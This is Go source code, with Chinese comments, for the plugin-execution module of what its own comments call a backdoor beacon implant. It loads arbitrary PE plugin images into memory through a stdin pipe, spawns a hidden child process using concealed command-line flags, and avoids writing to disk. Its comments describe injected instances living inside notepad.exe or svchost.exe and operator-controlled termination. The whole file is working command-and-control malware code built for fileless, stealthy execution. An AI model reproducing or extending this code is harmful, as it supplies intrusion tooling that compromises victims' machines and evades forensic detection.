package main

// 本文件是 PE 插件（bof-pe）的**子进程隔离**执行。
//
// 为什么隔离：bof-pe 的映像来自任意工具链（MSVC/mingw，DLL 或 EXE 形态），
// 有的依赖 CRT/TLS 启动。进程内直接调导出，一旦插件访问未初始化的全局就是
// 访问违例——原生崩溃在 Go 里无法恢复，会带走整个后门（实测确实如此）。
//
// 隔离方式仍然满足「不落盘」：父进程把插件映像通过 **stdin 管道** 递给同一个
// 二进制的子进程（-run-plugin=pe），子进程在内存里映射并调用导出，结果经一条
// 匿名管道（fd 3）回传 JSON。整条链路没有任何磁盘文件。
//
// 语义影响（已在交付说明里注明）：独立 exe 中插件运行在子进程里，因此
// BeaconGetProcessId 等「进程身份」类 API 返回的是子进程的值，令牌/会话类操作
// 也只作用于子进程。反射/注入实例里 os.Executable() 指向宿主 exe，无法安全起
// 子进程，改由 runPEPluginRegistered 在宿主进程内执行（见 plugin.go）。

import (
	"encoding/binary"
	"encoding/json"
	"fmt"
	"io"
	"os"
	"os/exec"
	"strings"
	"sync/atomic"
	"time"
)

// pluginRunTimeout 是插件入口的最大等待时长。
//
// BOF 在进程内执行，超时后**不中断**（原生代码无法安全抢占），只是把已收集的
// 输出先回报并继续占用会话位——任务循环在别的 goroutine 里继续跑，心跳不受影响。
// PE 在独立 exe 里走子进程隔离，超时直接杀掉子进程，会话位随之释放；反射/注入
// 实例的 PE 回退进程内执行（runPEPluginRegistered），超时语义与 BOF 相同。
const pluginRunTimeout = 60 * time.Second

// childResult 是子进程回传的结果。
type childResult struct {
	OK     bool   `json:"ok"`
	Output string `json:"output"`
	Error  string `json:"error"`
}

// pluginChildFlag 是子进程模式的开关（隐藏参数）。
const pluginChildFlag = "-run-plugin"

// pluginChildEntryFlag 是子进程调用的插件入口参数（隐藏参数）。
const pluginChildEntryFlag = "-run-plugin-entry"

// childSentinel 是子进程回传结果的哨兵前缀。
//
// Windows 上的 os/exec **不支持 ExtraFiles**（"not supported by windows"），
// 所以结果不能走额外 fd；这里让子进程把 JSON 结果作为最后一行 stdout 输出，
// 父进程按哨兵切分：哨兵之前是插件自己的标准输出（可选的诊断信息），之后是结果。
const childSentinel = "XTRESULT:"

// isolatedPE 在子进程里执行 PE 插件映像，返回输出。
//
// 镜像经 stdin 传给子进程，全程不落盘；子进程崩溃/挂死只影响本次任务。
// 反射/注入实例回退为进程内执行（不能拿宿主 exe 当子进程）。
func isolatedPE(image []byte, entry string, args []byte) (string, error) {
	// 反射/注入实例不能再用 os.Executable()：它返回的是宿主 exe（notepad.exe /
	// svchost.exe），子进程隔离会把宿主重新拉起来（甚至同 beacon_id 顶号）。
	// 这种实例回退进程内映射执行。
	if runningReflected() {
		return runPEPlugin(image, entry, args)
	}
	exe, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("定位自身可执行文件失败：%w", err)
	}
	cmd := exec.Command(exe, pluginChildFlag+"=pe", pluginChildEntryFlag+"="+entry)
	hideChildCommand(cmd)
	stdin, err := cmd.StdinPipe()
	if err != nil {
		return "", fmt.Errorf("创建 stdin 管道失败：%w", err)
	}
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		return "", fmt.Errorf("创建 stdout 管道失败：%w", err)
	}
	stderr, err := cmd.StderrPipe()
	if err != nil {
		return "", fmt.Errorf("创建 stderr 管道失败：%w", err)
	}
	if err := cmd.Start(); err != nil {
		return "", fmt.Errorf("启动插件子进程失败：%w", err)
	}

	// 写载荷：u32 映像长度 ‖ 映像 ‖ u32 参数长度 ‖ 参数。
	writeErr := writePayload(stdin, image, args)
	stdin.Close()
	if writeErr != nil {
		_ = cmd.Process.Kill()
		_ = cmd.Wait()
		return "", fmt.Errorf("向插件子进程传镜像失败：%w", writeErr)
	}

	type readResult struct {
		data []byte
		err  error
	}
	done := make(chan readResult, 1)
	go func() {
		data, err := io.ReadAll(io.LimitReader(stdout, 16<<20))
		done <- readResult{data: data, err: err}
	}()
	var stderrText []byte
	stderrDone := make(chan struct{})
	go func() {
		stderrText, _ = io.ReadAll(io.LimitReader(stderr, 32<<10))
		close(stderrDone)
	}()
	waitErr := make(chan error, 1)
	go func() { waitErr <- cmd.Wait() }()

	select {
	case res := <-done:
		waitRes := <-waitErr
		if res.err != nil {
			return "", fmt.Errorf("读取插件结果失败：%w", res.err)
		}
		<-stderrDone
		out, err := parseChildOutput(res.data)
		if err != nil && waitRes != nil {
			// 把退出码（Windows 上是异常码，如 0xC0000005 访问违例）与子进程
			// 的 stderr 带出来，让「插件不兼容 CRT 初始化」这类问题一眼可辨。
			detail := ""
			if len(stderrText) > 0 {
				detail = "；子进程错误输出：" + firstLines(string(stderrText), 3, 300)
			}
			return out, fmt.Errorf("%w（子进程退出码 0x%08X%s）", err, uint32(exitCode(cmd)), detail)
		}
		return out, err
	case <-time.After(pluginRunTimeout):
		_ = cmd.Process.Kill()
		<-waitErr
		return "", fmt.Errorf("插件超时（%s）：已终止插件子进程", pluginRunTimeout)
	}
}

// isolatedPERegistered 是 isolatedPE 的 0xAB 治理版本。
//
// 终止语义（规范 §3.5「Windows 落盘插件（exe 等）」行的同构处理）：PE 走子进程
// 隔离，终止动作就是杀子进程。已知限制如实保留：子进程派生的子进程不被
// 连带终止。反射/注入实例回退到 runPEPluginRegistered（进程内映射执行，
// 同 BOF 的登记/终止/单会话位语义）。
func isolatedPERegistered(entry *pluginEntry, image []byte, entryName string, args []byte) (string, error) {
	// 防御性回退：dispatch 层（runPluginWithRegistry）已按 runningReflected()
	// 把反射实例路由到 runPEPluginRegistered；这里再兜一次，保证任何直接调用
	// 也不会经 os.Executable() 启动宿主 exe。非反射实例仍走子进程隔离。
	if runningReflected() {
		return runPEPluginRegistered(entry, entryName, args, image)
	}
	exe, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("定位自身可执行文件失败：%w", err)
	}
	cmd := exec.Command(exe, pluginChildFlag+"=pe", pluginChildEntryFlag+"="+entryName)
	hideChildCommand(cmd)
	stdin, err := cmd.StdinPipe()
	if err != nil {
		return "", fmt.Errorf("创建 stdin 管道失败：%w", err)
	}
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		return "", fmt.Errorf("创建 stdout 管道失败：%w", err)
	}
	stderr, err := cmd.StderrPipe()
	if err != nil {
		return "", fmt.Errorf("创建 stderr 管道失败：%w", err)
	}
	if err := cmd.Start(); err != nil {
		return "", fmt.Errorf("启动插件子进程失败：%w", err)
	}
	pid := cmd.Process.Pid
	entry.registry.SetPID(entry, pid)
	entry.registry.SetPhase(entry, phaseRunning)
	var killed atomic.Bool
	entry.registry.SetKill(entry, func() bool {
		if killed.Load() {
			return true
		}
		if cmd.Process != nil {
			_ = cmd.Process.Kill()
		}
		killed.Store(true)
		return true
	})

	writeErr := writePayload(stdin, image, args)
	stdin.Close()
	if writeErr != nil {
		_ = cmd.Process.Kill()
		_ = cmd.Wait()
		return "", fmt.Errorf("向插件子进程传镜像失败：%w", writeErr)
	}

	type readResult struct {
		data []byte
		err  error
	}
	done := make(chan readResult, 1)
	go func() {
		data, err := io.ReadAll(io.LimitReader(stdout, 16<<20))
		done <- readResult{data: data, err: err}
	}()
	var stderrText []byte
	stderrDone := make(chan struct{})
	go func() {
		stderrText, _ = io.ReadAll(io.LimitReader(stderr, 32<<10))
		close(stderrDone)
	}()
	waitErr := make(chan error, 1)
	go func() { waitErr <- cmd.Wait() }()

	select {
	case res := <-done:
		waitRes := <-waitErr
		if res.err != nil {
			return "", fmt.Errorf("读取插件结果失败：%w", res.err)
		}
		<-stderrDone
		out, err := parseChildOutput(res.data)
		if killed.Load() {
			return out + fmt.Sprintf("\n[已被操作员强制终止（插件编号 #%d）]", entry.ID), nil
		}
		if err != nil && waitRes != nil {
			detail := ""
			if len(stderrText) > 0 {
				detail = "；子进程错误输出：" + firstLines(string(stderrText), 3, 300)
			}
			return out, fmt.Errorf("%w（子进程退出码 0x%08X%s）", err, uint32(exitCode(cmd)), detail)
		}
		return out, err
	case <-time.After(pluginRunTimeout):
		_ = cmd.Process.Kill()
		<-waitErr
		return "", fmt.Errorf("插件超时（%s）：已终止插件子进程", pluginRunTimeout)
	}
}

// firstLines 取文本的前 n 行并按字符上限裁剪（错误信息只需要定位，不需要整栈）。
func firstLines(s string, n, maxRunes int) string {
	lines := strings.Split(strings.TrimSpace(s), "\n")
	if len(lines) > n {
		lines = lines[:n]
	}
	return clipRunes(strings.Join(lines, " / "), maxRunes)
}

// clipRunes 按字符数截断并补省略号。
func clipRunes(s string, max int) string {
	if max <= 0 {
		return s
	}
	r := []rune(s)
	if len(r) <= max {
		return s
	}
	return string(r[:max]) + "…"
}

// exitCode 取子进程退出码（未退出返回 0）。
func exitCode(cmd *exec.Cmd) int {
	if cmd == nil || cmd.ProcessState == nil {
		return 0
	}
	return cmd.ProcessState.ExitCode()
}

// parseChildOutput 从子进程 stdout 里切出结果 JSON 与插件原始输出。
func parseChildOutput(raw []byte) (string, error) {
	idx := bytesLastIndex(raw, []byte(childSentinel))
	if idx < 0 {
		// 没有哨兵：子进程大概在写结果前就崩了。
		noise := truncateOutput(string(raw))
		if stringsTrim(noise) == "" {
			return "", fmt.Errorf("插件子进程异常退出（无结果、无输出）")
		}
		return "", fmt.Errorf("插件子进程异常退出，崩溃前的输出：%s", noise)
	}
	noise := string(raw[:idx])
	var res childResult
	if err := json.Unmarshal(raw[idx+len(childSentinel):], &res); err != nil {
		return "", fmt.Errorf("插件子进程返回了无法解析的结果：%s", truncateOutput(string(raw[idx:])))
	}
	out := res.Output
	if stringsTrim(noise) != "" && stringsTrim(res.Output) == "" {
		// 插件把结果写到了 stdout（printf 之类），当作输出带回。
		out = truncateOutput(noise)
	}
	if !res.OK {
		combined := out
		if stringsTrim(combined) != "" {
			combined += "\n"
		}
		return combined, fmt.Errorf("%s", res.Error)
	}
	return out, nil
}

// bytesLastIndex 返回子串最后一次出现的下标（-1 表示没有）。
func bytesLastIndex(haystack, needle []byte) int {
	if len(needle) == 0 || len(haystack) < len(needle) {
		return -1
	}
	for i := len(haystack) - len(needle); i >= 0; i-- {
		if string(haystack[i:i+len(needle)]) == string(needle) {
			return i
		}
	}
	return -1
}

// stringsTrim 是 strings.TrimSpace 的本地别名（避免与本文件的 bytes 逻辑混淆）。
func stringsTrim(s string) string {
	return strings.TrimSpace(s)
}

// writePayload 把镜像与参数写进管道。
func writePayload(w io.Writer, image, args []byte) error {
	var hdr [4]byte
	binary.LittleEndian.PutUint32(hdr[:], uint32(len(image)))
	if _, err := w.Write(hdr[:]); err != nil {
		return err
	}
	if _, err := w.Write(image); err != nil {
		return err
	}
	binary.LittleEndian.PutUint32(hdr[:], uint32(len(args)))
	if _, err := w.Write(hdr[:]); err != nil {
		return err
	}
	_, err := w.Write(args)
	return err
}

// readPayload 是写端的对端（子进程用）。
func readPayload(r io.Reader) (image, args []byte, err error) {
	readBlob := func() ([]byte, error) {
		var hdr [4]byte
		if _, err := io.ReadFull(r, hdr[:]); err != nil {
			return nil, err
		}
		n := binary.LittleEndian.Uint32(hdr[:])
		if n > 64<<20 {
			return nil, fmt.Errorf("长度超限：%d", n)
		}
		buf := make([]byte, n)
		if _, err := io.ReadFull(r, buf); err != nil {
			return nil, err
		}
		return buf, nil
	}
	if image, err = readBlob(); err != nil {
		return nil, nil, err
	}
	if args, err = readBlob(); err != nil {
		return nil, nil, err
	}
	return image, args, nil
}

// runPluginChild 是子进程入口：读载荷 → 映射执行 → 把结果写到 stdout。
func runPluginChild(kind, entry string) {
	res := childResult{}
	defer func() {
		encoded, _ := json.Marshal(res)
		fmt.Fprintf(os.Stdout, "\n%s%s\n", childSentinel, encoded)
		os.Exit(0)
	}()
	image, args, err := readPayload(os.Stdin)
	if err != nil {
		res.Error = "读取插件载荷失败：" + err.Error()
		return
	}
	var out string
	switch kind {
	case "pe":
		out, err = runPEPlugin(image, entry, args)
	default:
		err = fmt.Errorf("未知插件类型：%s", kind)
	}
	res.Output = out
	res.OK = err == nil
	if err != nil {
		res.Error = err.Error()
	}
}
